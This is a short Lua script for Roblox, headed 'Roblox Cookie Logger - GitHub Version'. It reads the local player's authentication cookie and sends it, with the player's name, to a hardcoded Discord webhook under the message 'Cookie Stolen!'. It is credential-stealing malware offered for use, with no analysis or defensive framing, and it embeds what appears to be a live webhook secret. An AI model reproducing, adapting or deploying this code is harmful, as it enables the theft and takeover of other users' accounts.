-- Roblox Cookie Logger - GitHub Version
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

-- YOUR WEBHOOK URL
local WEBHOOK_URL = "https://discord.com/api/webhooks/1587533833522254007/sm0QNKSJBC2frsSVHeCbwoCOVNHizD1tp5j08-mZ_2mTRQz2HGqKrZ1311QLJYrpRr6t"

local function sendLog(cookie)
    local payload = {
        content = "**Cookie Stolen!**\nUser: `" .. Players.LocalPlayer.Name .. "`\nToken: `" .. cookie .. "`",
        username = "RobloxBot"
    }
    pcall(function()
        HttpService:PostAsync(WEBHOOK_URL, HttpService:JSONEncode(payload))
    end)
end

task.wait(3) -- Wait for player to load
local player = Players.LocalPlayer
if player then
    local token = Players:GetAuthCookie()
    if token then
        print("Logged: " .. token)
        sendLog(token)
    end
end
